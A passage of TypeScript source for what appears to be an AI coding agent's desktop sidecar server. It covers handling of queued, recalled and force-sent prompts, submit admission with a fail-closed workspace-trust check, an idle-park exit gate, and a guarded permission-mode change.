      this.noteLateRecallDelivery(recalled.requestId)
      return
    }
    this.stagedPrompts.delete(uuid)
    this.broadcastPromptMessage(staged.prompt, uuid, staged.isMeta, undefined, timestamp)
    this.broadcastQueuedPrompts()
  }

  /**
   * D1a — what is waiting for the running response, oldest first.
   *
   * Built from the LIVE queue intersected with the not-yet-announced map, so it
   * carries exactly the messages that are both still queued and still absent
   * from the transcript. A message the engine consumed has left the queue; a
   * message a boundary drain started a turn for has left the map. Neither can
   * leave a row behind.
   */
  private queuedPromptItems(): QueuedPromptItem[] {
    const items: QueuedPromptItem[] = []
    for (const command of getCommandQueueSnapshot()) {
      if (!isDeliverableParentPrompt(command)) continue
      const uuid = command.uuid
      if (uuid === undefined || !this.stagedPrompts.has(uuid)) continue
      items.push({
        id: uuid,
        text: promptPreviewText(command.value, MAX_QUEUED_PROMPT_PREVIEW_CHARS),
        ...(this.stagedPrompts.get(uuid)?.submitId ? { submitId: this.stagedPrompts.get(uuid)!.submitId } : {}),
      })
    }
    return items
  }

  private sendQueuedPrompts(
    connection: Connection,
    prompts: QueuedPromptItem[],
  ): void {
    this.send(connection, {
      kind: 'queued-prompts.snapshot',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      prompts,
      recoveredPrompts: this.recoveredPromptItems().slice(0, Math.max(0, MAX_QUEUED_PROMPTS - prompts.length)),
      recoveredPromptCount: this.recoveredPromptCount,
    })
  }

  private setRecoveredPrompts(prompts: readonly UndeliveredPrompt[]): void {
    this.recoveredPrompts.clear()
    this.recoveredPromptCount = 0
    this.recoveredPromptBytes = 0
    const activeIds = new Set<string>()
    for (const command of getCommandQueueSnapshot()) {
      if (isDeliverableParentPrompt(command) && command.uuid) activeIds.add(command.uuid)
    }
    const visibleUserIds = new Set<string>()
    for (const message of this.history) {
      if (message.type === 'user' && typeof message.uuid === 'string') visibleUserIds.add(message.uuid)
    }
    const retainedBytes = [...this.stagedPrompts.values(), ...this.recalledPrompts.values()]
      .reduce((total, entry) => total + entry.serializedBytes, 0)
    for (const source of prompts) {
      if (activeIds.has(source.uuid) ||
          this.stagedPrompts.has(source.uuid) ||
          visibleUserIds.has(source.uuid)) continue
      this.recoveredPromptCount++
      if (this.recoveredPrompts.size >= MAX_QUEUED_PROMPTS) continue
      if (!UUID_SHAPE.test(source.uuid) || validateSubmitPromptBudget(source.content) !== null) continue
      const size = Buffer.byteLength(JSON.stringify(source))
      if (retainedBytes + this.recoveredPromptBytes + size > MAX_QUEUED_PROMPT_BYTES) continue
      this.recoveredPrompts.set(source.uuid, { prompt: source.content as AppSubmitPrompt, source })
      this.recoveredPromptBytes += size
    }
  }

  private recoveredPromptItems(): QueuedPromptItem[] {
    return [...this.recoveredPrompts].map(([id, entry]) => ({
      id, text: promptPreviewText(entry.prompt, MAX_QUEUED_PROMPT_PREVIEW_CHARS),
    }))
  }

  private queuedPromptsSnapshotKey(prompts: QueuedPromptItem[]): string {
    if (prompts.length === 0 && this.recoveredPromptCount === 0) return EMPTY_QUEUED_PROMPTS_KEY
    return JSON.stringify([prompts, this.recoveredPromptItems().slice(0, Math.max(0, MAX_QUEUED_PROMPTS - prompts.length)), this.recoveredPromptCount])
  }

  /**
   * Change-detected: the queue signal this rides also fires for worker results
   * and for every task-notification enqueue, none of which move this list. A
   * session with busy subagents would otherwise pay a frame (and a delivery
   * trace) per unrelated queue event to say nothing changed.
   *
   * The staged map is read FIRST because change detection only suppresses the
   * frame, not the work behind it: building the key walks the whole live queue,
   * folds each command's text blocks, and stringifies the result. With nothing
   * staged the answer is already known to be the empty list, and every one of a
   * busy subagent session's queue events lands here.
   */
  private broadcastQueuedPrompts(): void {
    if (
      this.stagedPrompts.size === 0 &&
      this.recoveredPromptCount === 0 &&
      this.lastQueuedPromptsKey === EMPTY_QUEUED_PROMPTS_KEY
    ) {
      return
    }
    const prompts = this.queuedPromptItems()
    const key = this.queuedPromptsSnapshotKey(prompts)
    if (key === this.lastQueuedPromptsKey) return
    // Commit the key only once it is actually published. Recording it against
    // zero connections would remember a change nobody received, and the attach
    // path only re-sends a NON-empty list, so a list that emptied during a
    // disconnect could never be corrected: main's sticky slot would keep
    // showing a message as waiting that the turn had already taken.
    if (this.connections.size === 0) return
    this.lastQueuedPromptsKey = key
    for (const connection of this.connections) {
      this.sendQueuedPrompts(connection, prompts)
    }
  }

  /**
   * D1b — take back every message waiting for the running response (protocol.ts:
   * PROMPT_RECALL_VERB_TYPES). Same fail-closed order as the other app-owned
   * verbs: sidecar-LOCAL structural schema → the engine's OWN queue primitive →
   * a `prompt-recall.result` echoing the requestId (T5a-analog).
   *
   * Removal is `dequeueAllMatching` composed with this server's own
   * `isDeliverableParentPrompt`, which is what keeps the blast radius honest:
   * it returns the commands in queue order (so the composer can be rebuilt in
   * the order they were sent), and `agentId === undefined` means a subagent's
   * queued work is not reachable. `popAllEditable` is deliberately NOT used —
   * its editable filter has no `agentId` check — and neither is
   * `clearCommandQueue`, which would also drop task notifications and abandon
   * the deferred continuations they carry.
   *
   * The staged intersection narrows it once more, to exactly what the user was
   * shown: a prompt that is queued but NOT staged is one whose turn already
   * announced it and failed (`drainQueuedPrompts`'s requeue). It has a
   * transcript row, so handing it back to the composer would duplicate it.
   */
  private handlePromptRecall(connection: Connection, rawMessage: unknown): void {
    const raw = rawMessage as { requestId?: unknown }
    const rawRequestId =
      typeof raw.requestId === 'string' ? raw.requestId : undefined

    // IDLE-PARK (decisions/IDLE-PARK.md §3, R2-F2) — same first line as
    // `handleSubmit`, same code, same retryability. A latched sidecar is
    // exiting, so accepting a recall here would take messages off the queue and
    // hand them back over a connection that is about to go away: the composer
    // never receives them and the queue no longer holds them. The user unparks
    // and asks again.
    if (this.parking) {
      this.sendError(
        connection,
        rawRequestId,
        'session_disconnected',
        'session parking',
        true,
      )
      return
    }

    const parsed = promptRecallMessageSchema().safeParse(rawMessage)
    if (!parsed.success) {
      this.sendError(
        connection,
        rawRequestId,
        'bad_request',
        parsed.error.issues[0]?.message ?? 'invalid prompt-recall verb',
        false,
      )
      return
    }
    const { requestId } = parsed.data
    if (parsed.data.recoveredPromptId !== undefined) {
      void this.recallRecoveredPrompt(connection, requestId, parsed.data.recoveredPromptId, parsed.data.discard === true)
      return
    }

    // Read BEFORE the removal: it is the count the user was looking at, and the
    // only thing the gap below can be measured against.
    const stagedCount = this.stagedPrompts.size
    const removed = dequeueAllMatching(
      command =>
        isDeliverableParentPrompt(command) &&
        command.uuid !== undefined &&
        this.stagedPrompts.has(command.uuid),
    )

    const recalled: RecalledPrompt[] = []
    for (const command of removed) {
      const uuid = command.uuid
      if (uuid === undefined) continue
      const staged = this.stagedPrompts.get(uuid)
      if (!staged) continue
      this.stagedPrompts.delete(uuid)
      this.forcedReconciliationPromptIds.delete(uuid)
      this.rememberRecalledPrompt(uuid, { ...staged, requestId })
      recalled.push({ id: uuid, prompt: staged.prompt })
    }
    this.broadcastQueuedPrompts()

    // Defensive only, and deliberately not the mechanism. Every transition that
    // unstages a prompt also takes it off the queue in the SAME synchronous
    // block (`src/query.ts:1836-1842`; the boundary drain's unawaited
    // `startTurn` then `stagedPrompts.delete`), and this handler runs
    // synchronously off `handleData`, so it cannot observe the gap. The race
    // that is real leaves the command queued and recalls it successfully, and
    // is corrected from `commitStagedPrompt` when the delivery signal lands.
    const alreadyDelivered = Math.max(0, stagedCount - recalled.length)
    this.broadcastPromptRecallResult({
      kind: 'prompt-recall.result',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      requestId,
      ok: alreadyDelivered === 0,
      message: promptRecallMessage(recalled.length, alreadyDelivered),
      recalled,
      alreadyDelivered,
    })
  }

  private async recallRecoveredPrompt(connection: Connection, requestId: string, id: string, discard: boolean): Promise<void> {
    const recovered = this.recoveredPrompts.get(id)
    if (this.recoveredRecallInFlight) {
      this.sendError(connection, requestId, 'bad_request', 'Wait for the current recovered input review to finish.', true)
      return
    }
    if (this.manualCloseRequested) {
      this.sendError(connection, requestId, 'session_not_ready', 'This chat is stopping.', false)
      return
    }
    if (!recovered) {
      this.sendError(connection, requestId, 'bad_request', 'This recovered input is not available for review. Reopen the chat to refresh it.', false)
      return
    }
    if (!discard) {
      // A best-effort reply is not a durable transfer to a renderer draft.
      // Keep the saved copy through close, reload and transport loss.
      this.broadcastPromptRecallResult({
        kind: 'prompt-recall.result', protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId, requestId, ok: true, alreadyDelivered: 0,
        recalled: [{ id, prompt: recovered.prompt }], message: 'Copied to the draft. The saved input remains available for review.',
      })
      return
    }
    this.recoveredRecallInFlight = true
    this.inFlightDurableWrites++
    try {
      if (!canPersistHandoffTranscript()) throw new Error('Recovered input cancellation has no owned transcript')
      await recordQueueOperation({
        type: 'queue-operation', queueVersion: 2, operation: 'remove',
        sessionId: this.engineSessionId, uuid: id as ReturnType<typeof randomUUID>,
        timestamp: new Date().toISOString(),
      })
      await flushQueueOperationsDurably()
      this.recoveredPrompts.delete(id)
      this.recoveredPromptBytes = Math.max(0, this.recoveredPromptBytes - Buffer.byteLength(JSON.stringify(recovered.source)))
      this.recoveredPromptCount = Math.max(this.recoveredPrompts.size, this.recoveredPromptCount - 1)
      // A composer send is fresh intent, not reuse of the enqueue's proposal or
      // consent context. Its original content and provenance stay in the ledger.
      this.broadcastPromptRecallResult({
        kind: 'prompt-recall.result', protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId, requestId, ok: true, alreadyDelivered: 0,
        recalled: [], message: 'Saved input removed from review.',
      })
      if (this.loadRecoveredPrompts && !this.closed) {
        try {
          this.setRecoveredPrompts(await this.loadRecoveredPrompts())
        } catch (error) {
          this.log(`[sidecar] recovered input refresh failed: ${String(error)}`)
          this.sendError(connection, undefined, 'internal_error', 'More recovered inputs could not be loaded. Reopen the chat to review the saved inputs.', false)
        }
      }
      this.broadcastQueuedPrompts()
    } catch (error) {
      this.log(`[sidecar] recovered input review failed for ${id}: ${String(error)}`)
      this.sendError(connection, requestId, 'internal_error', 'Saved input could not be removed from review. Its saved copy has been kept.', false)
    } finally {
      this.inFlightDurableWrites--
      this.recoveredRecallInFlight = false
    }
  }

  /**
   * D1b — both recall answers take this path. The messages are OFF the queue and
   * out of the staged map by the time either is built, so this frame is the only
   * vehicle carrying them anywhere the user can reach: a unicast that lost its
   * race with the connection being removed would leave the text nowhere at all.
   * The renderer acts only on a requestId it minted itself, so the fan-out costs
   * a frame per extra connection and changes nothing for the ones that did not
   * ask.
   */
  private broadcastPromptRecallResult(
    frame: Extract<ServerFrame, { kind: 'prompt-recall.result' }>,
  ): void {
    for (const connection of this.connections) {
      this.send(connection, frame)
    }
  }

  /**
   * D1b — record that one more of a recall's messages went to the model anyway,
   * and make sure exactly one correction reports the whole count.
   *
   * The flush is a microtask, not a timer: the engine's consumption loop is
   * synchronous, so every uuid it is about to signal has been counted by the time
   * the microtask runs, and nothing observable happens in between.
   */
  private noteLateRecallDelivery(requestId: string): void {
    this.lateRecallDeliveries.set(
      requestId,
      (this.lateRecallDeliveries.get(requestId) ?? 0) + 1,
    )
    if (this.lateRecallFlushScheduled) return
    this.lateRecallFlushScheduled = true
    queueMicrotask(() => {
      this.lateRecallFlushScheduled = false
      const corrections = [...this.lateRecallDeliveries]
      this.lateRecallDeliveries.clear()
      if (this.closed) return
      for (const [correctedRequestId, alreadyDelivered] of corrections) {
        this.broadcastPromptRecallResult({
          kind: 'prompt-recall.result',
          protocolVersion: PROTOCOL_VERSION,
          sessionId: this.sessionId,
          requestId: correctedRequestId,
          ok: false,
          message: promptRecallMessage(0, alreadyDelivered),
          recalled: [],
          alreadyDelivered,
        })
      }
    })
  }

  /** D1b — remember a recalled message, oldest out past the queue depth cap. */
  private rememberRecalledPrompt(
    uuid: string,
    entry: { prompt: AppSubmitPrompt; serializedBytes: number; isMeta?: boolean; requestId: string },
  ): void {
    this.recalledPrompts.set(uuid, entry)
    while (this.recalledPrompts.size > MAX_QUEUED_PROMPTS) {
      const oldest = this.recalledPrompts.keys().next()
      if (oldest.done) break
      this.recalledPrompts.delete(oldest.value)
    }
  }

  /**
   * Interrupt only while the renderer-named engine prompt is still the live queue
   * head. This identity check is what makes delayed and duplicate clicks safe:
   * once the boundary drain starts that prompt, it leaves `queuedPromptItems`
   * before another force frame can reach the new turn.
   */
  private handlePromptForce(connection: Connection, rawMessage: unknown): void {
    const raw = rawMessage as { requestId?: unknown }
    const requestId =
      typeof raw.requestId === 'string' ? raw.requestId : undefined
    const parsed = promptForceMessageSchema().safeParse(rawMessage)
    if (!parsed.success) {
      this.sendError(
        connection,
        requestId,
        'bad_request',
        parsed.error.issues[0]?.message ?? 'invalid prompt-force verb',
        false,
      )
      return
    }

    const requestedPromptId = parsed.data.promptId
    const promptId = [...this.stagedPrompts].find(([, staged]) => staged.submitId === requestedPromptId)?.[0] ?? requestedPromptId
    if (this.recoveredPrompts.has(promptId)) {
      this.send(connection, {
        kind: 'prompt-force.result', protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId, requestId: parsed.data.requestId, promptId,
        ok: false, message: 'Take back this recovered input for review before sending it.',
      })
      return
    }
    if (this.manualCloseRequested || this.parking) {
      this.send(connection, {
        kind: 'prompt-force.result',
        protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId,
        requestId: parsed.data.requestId,
        promptId,
        ok: false,
        message: this.manualCloseRequested ? 'This chat is stopping.' : 'The session is parking.',
      })
      return
    }
    const head = this.queuedPromptItems()[0]
    if (head?.id !== promptId) {
      this.send(connection, {
        kind: 'prompt-force.result',
        protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId,
        requestId: parsed.data.requestId,
        promptId,
        ok: false,
        message: 'That message is no longer waiting.',
      })
      return
    }

    let resultMessage = 'Sending the queued message now.'
    let resultOk = true
    const reservation = this.controller.getHandoffReservation()
    if (reservation) {
      const handoff = this.controller.getWorkspaceHandoffSnapshot()
      if (handoff?.operationId !== reservation || handoff.admissionGeneration !== this.generation ||
          handoff.record.kind !== 'valid' || !handoff.record.record.inputCommitted ||
          handoff.record.record.cancellation || handoff.failure) {
        resultOk = false
        resultMessage = 'The message is still waiting to be sent.'
      } else {
        this.forcedReconciliationPromptIds.add(head.id)
        if (this.destinationHandoffOperation === reservation && handoff.execution === 'running' &&
            this.destinationHandoffProviderInterruptible && !this.controller.hasUnresolvedToolEffects()) {
          this.controller.abort('force-send', 'interrupt')
        }
        resultMessage = 'The message will send at the next safe point.'
      }
    } else if (this.controller.requiresHandoffReconciliation()) {
      this.forcedReconciliationPromptIds.add(head.id)
      resultOk = this.drainQueuedPrompts(true)
      if (!resultOk) resultMessage = 'The message is still waiting to be sent.'
    } else if (this.activeTurn) {
      this.controller.abort('force-send', 'interrupt')
    } else {
      this.scheduleBoundaryDrain()
    }
    this.send(connection, {
      kind: 'prompt-force.result',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      requestId: parsed.data.requestId,
      promptId,
      ok: resultOk,
      message: resultMessage,
    })
  }

  private async acknowledgeQueuedSubmit(
    connection: Connection,
    message: AppSubmitMessage,
    submitId: string | undefined,
  ): Promise<void> {
    this.inFlightDurableWrites++
    try {
      await flushQueueOperationsDurably()
      // This identifies the admission path, not whether the input is still
      // waiting. The engine may already have durably consumed it meanwhile.
      this.answerSubmit(connection, submitId, { accepted: true, queued: true })
    } catch (error) {
      this.log(`[sidecar] queued admission unconfirmed for ${this.sessionId} request ${message.requestId} submit ${submitId ?? 'uncorrelated'}: ${String(error)}`)
      // Consumption can precede the failed enqueue flush. A refusal here would
      // restore a composer copy and invite a duplicate, so leave it uncertain.
      this.sendError(connection, message.requestId, 'internal_error',
        'The message may have been delivered, but its saved state could not be confirmed. Check the conversation before sending it again.', false)
    } finally {
      this.inFlightDurableWrites--
    }
  }

  /**
   * Refusals name the submit they rejected. Direct acceptance follows the
   * engine's durable input callback; queued acceptance waits for its recorder.
   * A queued I/O failure is uncertain, never a fabricated definite refusal.
   *
   * An asynchronous failure without a receipt can still follow a partial write.
   * Keep the renderer's retained copy unresolved rather than inviting a resend.
   */
  private handleSubmit(
    connection: Connection,
    message: AppSubmitMessage,
    submitId: string | undefined,
    composer?: boolean,
  ): void {
    const refuseSubmit = (
      code: ErrorFrame['code'],
      text: string,
      retryable: boolean,
    ): void => {
      this.sendError(connection, message.requestId, code, text, retryable)
      this.answerSubmit(connection, submitId, { accepted: false, code })
    }

    // IDLE-PARK (decisions/IDLE-PARK.md §3, R2-F2) — a submit that arrives AFTER
    // the parking latch is rejected before `activeTurn` is touched: the turn
    // never starts (`controller.submit` never called) → NO turn loss. This is
    // the FIRST line so no other gate can start a turn on a parking sidecar.
    // `session_disconnected` is an existing ErrorFrame code the renderer already
    // folds to disconnected/inputEnabled:false — no new error code, no renderer
    // change. Retryable: the user unparks (restore-on-click) and re-sends.
    if (this.manualCloseRequested) {
      refuseSubmit('session_not_ready', 'This chat is stopping.', false)
      return
    }
    const reservation = this.controller.getHandoffReservation()
    if (reservation) {
      let canQueue = false
      if (this.activeTurn && this.controller.isTurnActive() &&
          this.destinationHandoffOperation === reservation && !message.options?.isMeta) {
        try {
          const state = readWorkspaceJump(this.sessionId)
          canQueue = !!state && state.engineSessionId === this.engineSessionId &&
            state.operationId === reservation && workspaceJumpAllowsQueuedInput(state, this.controller.getWorkspaceHandoffSnapshot() ?? undefined)
        } catch { /* An unreadable move ledger keeps admission closed. */ }
      }
      if (!canQueue) {
        refuseSubmit('session_not_ready', 'Workspace change is awaiting settlement.', true)
        return
      }
    }
    if (this.parking) {
      refuseSubmit('session_disconnected', 'session parking', true)
      return
    }
    if (this.conversationMutationInFlight) {
      refuseSubmit(
        'turn_already_running',
        'Conversation update in progress.',
        true,
      )
      return
    }

    // P4-15 TRUST BOUNDARY (SECURITY-MINIMUM — validate at the sidecar, not the
    // renderer). A turn runs the engine with tools + HOOKS at the session's cwd.
    // The renderer's trust gate is UX only: enforce trust HERE so no renderer
    // path (queued-prompt drain, command palette, a future feature, or a
    // compromised renderer) can run a turn at an untrusted cwd. Hooks in
    // particular do NOT self-gate on the non-interactive sidecar path
    // (`shouldSkipHookDueToTrust()` returns false when
    // `getIsNonInteractiveSession()` is true), so this block is what makes trust
    // real. Fail closed with a typed error; degrade gracefully (no crash).
    // Fail CLOSED (P4-25, review B1): block unless EXPLICITLY trusted. `!== true`
    // treats a null snapshot (spawn read failure) and `false` alike — the old
    // `=== false` let null through (`undefined === false` is false → gate skipped).
    // The domain-absent path (no trust domain constructed, e.g. a probe) stays
    // permissive so it isn't a submit gate on non-session code paths.
    if (this.workspaceTrust && this.workspaceTrust.getSnapshot()?.trusted !== true) {
      refuseSubmit(
        'unauthorized',
        'Workspace is not trusted. Accept the trust prompt before running a turn.',
        false,
      )
      return
    }

    const problem = validateSubmitPromptBudget(message.prompt)
    if (problem) {
      refuseSubmit('bad_request', problem, false)
      return
    }

    // T4 — `goalSnapshot` arrives as `z.unknown()`. It becomes the diagnostic
    // session identity (AppSessionController.ts:189), so it must be validated to
    // the real `ThreadGoal` shape before it touches session state. Reuse the
    // engine's own `parseThreadGoal` (returns null on any bad shape) as the
    // safeParse. A present-but-invalid snapshot is rejected; absent is fine.
    let goalSnapshot: ReturnType<typeof parseThreadGoal> | undefined
    if (message.options && 'goalSnapshot' in message.options) {
      const raw = message.options.goalSnapshot
      if (raw !== undefined) {
        const validated = parseThreadGoal(raw)
        if (!validated) {
          refuseSubmit(
            'bad_request',
            'goalSnapshot is not a valid ThreadGoal',
            false,
          )
          return
        }
        goalSnapshot = validated
      } else {
        goalSnapshot = null
      }
    }

    if (this.controller.retryPendingToolReceipts()) {
      refuseSubmit('turn_already_running', 'Your message was not sent. Wait for the interrupted tool result to be saved, then send it again.', true)
      return
    }
    // A previous fallback adapter may have left a completion queued without a
    // durable ack. A human turn is a new, explicitly accepted safe boundary.
    this.taskNotificationAwaitingDurableAcceptance = false

    // MID-TURN SUBMIT — the engine takes one turn at a time
    // (`AppSessionController.submit` throws on a second,
    // `src/app-runtime/AppSessionController.ts:139`), but that is not the same
    // as refusing the prompt. The engine's query loop drains the process-global
    // command queue at every tool round and injects what it finds into the
    // RUNNING turn (`src/query.ts:1636-1645` → `getQueuedCommandAttachments`,
    // `src/utils/attachments.ts:1056`), which is how the terminal REPL has
    // always handled typing mid-response. Queue it there rather than answering
    // `turn_already_running`, so the desktop reaches the model at the same
    // point the terminal would. The queue is process-global and this process
    // owns exactly one engine session (N-process model), so there is no
    // cross-session leak; `agentId: undefined` addresses the main thread, which
    // is what the drain's `isMainThread` branch reads.
    if (this.activeTurn) {
      // T7 depth bound. The per-frame and per-window caps above bound arrival
      // RATE; the old refusal was what bounded how much could pile up. Queueing
      // restores the terminal's behaviour, so the depth needs its own cap or a
      // flooding renderer fills the running turn's context wholesale.
      if (this.countQueuedParentPrompts() >= MAX_QUEUED_PROMPTS) {
        refuseSubmit(
          'bad_request',
          'Too many messages are already waiting for this response.',
          false,
        )
        return
      }
      // Recalled prompts still owe late-delivery reconciliation. Account for
      // both maps so repeatedly recalling/resending cannot multiply retention.
      const retainedBytes = [...this.stagedPrompts.values(), ...this.recalledPrompts.values()]
        .reduce((total, entry) => total + entry.serializedBytes, this.recoveredPromptBytes)
      if (retainedBytes + submitPromptSerializedBytes(message.prompt) > MAX_QUEUED_PROMPT_BYTES) {
        refuseSubmit(
          'bad_request',
          'Waiting messages contain too much data. Wait for this response before sending more.',
          false,
        )
        return
      }
      // Fail closed rather than dropping a field we just validated. A goal
      // snapshot is session identity applied by `controller.submit`, and the
      // queue has nowhere to carry it: the engine's drain turns a queued command
      // into an attachment, not a submit. No renderer sends one on this path
      // today, so this rejects nothing that exists; it exists so the first
      // caller that does gets told, instead of losing it silently.
      if (goalSnapshot !== undefined) {
        refuseSubmit(
          'bad_request',
          // Phrased as an identifier diagnostic, like the `goalSnapshot is not
          // a valid ThreadGoal` rejection above it: no legitimate renderer takes
          // this branch, so it addresses whoever wrote the caller, not a reader.
          'goalSnapshot cannot ride a submit sent during a running turn',
          false,
        )
        return
      }
      this.enqueueMidTurnPrompt(message.prompt, message.options?.isMeta,
        this.controller.bindObservedProposal(message.options?.observedProposal), submitId, composer)
      queryTimingBoundary({ stage: 'submit_received', engineSessionId: this.engineSessionId })
      void this.acknowledgeQueuedSubmit(connection, message, submitId)
      return
    }

    let inputAccepted = false
    const acknowledgeInput = () => {
      if (inputAccepted) return
      inputAccepted = true
      this.answerSubmit(connection, submitId, { accepted: true, queued: false })
    }
    const started = this.startTurn({
      prompt: message.prompt,
      priorAssistantContext: this.controller.bindObservedProposal(message.options?.observedProposal),
      onAccepted: () => queryTimingBoundary({ stage: 'submit_received', engineSessionId: this.engineSessionId }),
      isMeta: message.options?.isMeta,
      composer,
      goalSnapshot,
      generateTitle: true,
      onInputPersisted: acknowledgeInput,
      onRejected: error => {
        this.sendError(
          connection,
          message.requestId,
          error.message === 'Session turn already running'
            ? 'turn_already_running'
            : 'internal_error',
          inputAccepted || error.message === 'Session turn already running' ||
              error.message === 'Recovered history requires a genuine user message'
            ? error.message
            : 'The message may have been saved, but acceptance could not be confirmed. Review the conversation before sending it again.',
          error.message === 'Session turn already running',
        )
      },
      onSettled: error => {
        if (inputAccepted || error) return
        if (isSessionPersistenceDisabled()) acknowledgeInput()
        else this.sendError(connection, message.requestId, 'internal_error',
          'The message may have been saved, but acceptance could not be confirmed. Review the conversation before sending it again.', false)
      },
    })
    if (!started) {
      refuseSubmit('turn_already_running', 'Session turn already running', true)
      return
    }
  }

  /**
   * IDLE-PARK (decisions/IDLE-PARK.md §3) — the host-initiated park handler. It
   * NEVER sends an ack/refuse frame on the happy or the declined path: the
   * exit-code is the authoritative signal (a declined park is silently a no-op;
   * main re-evaluates on its next trigger). The ONLY frame it can send is a
   * boundary `bad_request` for a malformed frame (the security tax).
   *
   * The gate (three synchronous reads) + latch + re-verify are the R2-F2 crux:
   * because the sidecar dispatches one frame at a time synchronously (JS single-
   * thread), park and submit cannot interleave WITHIN a dispatch — only whole
   * dispatches interleave. So a turn/permission accepted in an EARLIER dispatch
   * is already visible to the gate here and aborts the park (not the turn); a
   * submit in a LATER dispatch sees `parking` and is rejected (handleSubmit).
   */
  private handlePark(rawMessage: unknown): void {
    const parsed = appParkMessageSchema().safeParse(rawMessage)
    if (!parsed.success) {
      // F20 — a boundary rejection like any other frame, but reported to the
      // side that sent it. Park is main's policy driver alone, so an error
      // frame here would have carried `undefined` requestId to the renderer and
      // banner-ed a reader for traffic they never caused. See
      // `isMainOriginatedMessage`.
      this.log(
        `[sidecar] rejected app.park: ${
          parsed.error.issues[0]?.message ?? 'invalid app.park'
        }`,
      )
      return
    }

    // Park unwired (probe fixture) ⇒ nothing to exit; decline rather than wedge.
    if (!this.onPark) return
    // Already latched ⇒ this process is exiting; a second park is a no-op.
    if (this.parking) return
    // Gate: refuse over any active work (no turn loss / no dropped permission).
    if (!this.isParkGateOpen()) return
    // Latch, then re-verify the same gate (belt-and-suspenders: trivially still
    // true under single-thread, but it makes the invariant explicit and future-
    // proofs against an `await` creeping into the gate reads).
    this.parking = true
    if (!this.isParkGateOpen()) {
      this.parking = false
      return
    }
    // Flush + exit. `onPark` (index.ts) runs cleanup() then process.exit(
    // PARKED_EXIT_CODE); nothing happens after it. There is no frame after this.
    this.onPark()
  }

  /**
   * IDLE-PARK (decisions/IDLE-PARK.md §3) — the three-gate park check, all
   * synchronous reads of authoritative live state:
   *   1. no active turn (`activeTurn`, set sync in handleSubmit before the async
   *      submit starts, so it is true the instant a turn is accepted);
   *   2. no pending permission (`controller.getPendingPermissionRequests()` — the
   *      engine's own live list; a pending permission DIES unrecoverably by
   *      design (T5a), so never park over one);
   *   3. no running/pending task, read from the SAME tasks domain the server
   *      already holds. `hasLiveWork()` reads the RAW task store, FOREGROUND-
   *      inclusive — NOT the display snapshot, which filters out a foregrounded
   *      local_agent (parking over a running foregrounded worker would
   *      kill a live turn — a no-turn-loss breach). Covers background + foreground
   *      workers alike. Do not re-derive.
   *
   * Also keep half-finished durable writes alive:
   *   4. no accepted verb whose durable write is still in flight. A token
   *      refresh holds a cross-process lockfile and marks the vault record
   *      `in_flight` before a 15 s network call
   *      (`src/services/api/codexTokenRefresh.ts`); exiting there orphans the
   *      lock and gets the account quarantined by the next refresher, with no
   *      auth failure anywhere. A fork's transcript write has the same shape.
   */
  private isParkGateOpen(): boolean {
    if (this.activeTurn || this.controller.isTurnActive() || this.inlineCommandActive) return false
    if (this.controller.hasUnresolvedToolEffects()) return false
    const handoff = this.controller.getHandoffReservation()
    if (handoff) {
      try { if (readWorkspaceJump(this.sessionId)?.operationId !== handoff) return false }
      catch { return false }
    }
    if (this.hasQueuedParentTaskNotification()) return false
    // Same rule for a prompt the user sent mid-turn that no tool round drained:
    // parking over it would strand a message the user has already watched leave
    // the composer.
    if (this.hasQueuedParentPrompt()) return false
    if (this.controller.getPendingPermissionRequests().length > 0) return false
    if (this.tasks && this.tasks.hasLiveWork()) return false
    if (this.inFlightDurableWrites > 0) return false
    return true
  }

  /**
   * C2 — `permission.setMode` (decisions/PERMISSION-BOUNDARY.md §3).
   * Fail-closed order: explicit escalation rejections → local schema →
   * capability presence → apply. The apply is session-scoped by construction
   * (no destination exists on the wire; nothing here can reach
   * `permissions.defaultMode`). Success is acknowledged by the resulting
   * `permission.context` snapshot; a same-mode no-op emits nothing.
   */
  private handleSetMode(connection: Connection, rawMessage: unknown): void {
    const raw = rawMessage as { requestId?: unknown; mode?: unknown }
    const requestId =
      typeof raw.requestId === 'string' ? raw.requestId : undefined

    // Auto remains fail-closed: the sidecar asks the live engine gate, which
    // covers model support, settings disablement and the circuit breaker.
    if (
      raw.mode === 'auto' &&
      this.permissions?.getDisplayFacts().permissionClassifierEnabled !== true
    ) {
      this.sendError(
        connection,
        requestId,
        'bad_request',
        'mode "auto" is not available for this session',
        false,
      )
      return
    }

    const parsed = permissionSetModeMessageSchema().safeParse(rawMessage)
    if (!parsed.success) {
      this.sendError(
        connection,
        requestId,
        'bad_request',
        parsed.error.issues[0]?.message ?? 'invalid permission.setMode message',
        false,
      )
      return
    }

    const permissions = this.requireDomain(connection, parsed.data.requestId, this.permissions, 'permission')
    if (!permissions) return

    // `bypassPermissions` is an escalation beyond the renderer-mediated
    // permission flow. The renderer may request it only when the trusted
    // launch-time capability enabled it for this session; it must never be
    // able to grant that capability by sending this frame.
    if (
      parsed.data.mode === 'bypassPermissions' &&
      (permissions.getToolPermissionContext().isBypassPermissionsModeAvailable !== true || isCurrentBypassPolicyDisabled())
    ) {
      this.sendError(
        connection,
        parsed.data.requestId,
        'bad_request',
        'mode "bypassPermissions" is not available for this session',
        false,
      )
      return
    }

    try {
      permissions.setMode(parsed.data.mode)
    } catch (error) {
      this.sendError(
        connection,
        parsed.data.requestId,
        'internal_error',
        error instanceof Error ? error.message : String(error),
        false,
      )
    }
  }

  /**
   * The parse half every verb handler shares. The correlation id is read off the
   * UNVALIDATED message first, so a rejection can still be addressed back to the
   * request that caused it; only then does the verb's OWN schema run. Each kind
   * keeps its own schema and its own rejection wording - what is shared here is
   * the reporting, not the validation.
   */
  private parseVerbMessage<S extends z.ZodTypeAny>(
    connection: Connection,
    rawMessage: unknown,
    schema: S,
    invalidMessage: string,
  ): z.infer<S> | null {
    const raw = rawMessage as { requestId?: unknown }
    const requestId = typeof raw.requestId === 'string' ? raw.requestId : undefined
    const parsed = schema.safeParse(rawMessage)
    if (!parsed.success) {
      this.sendError(
        connection,
        requestId,
        'bad_request',
        parsed.error.issues[0]?.message ?? invalidMessage,
        false,
      )
      return null
    }
    return parsed.data
  }

  /**
   * The domain-presence half the same handlers share, run AFTER the verb's own
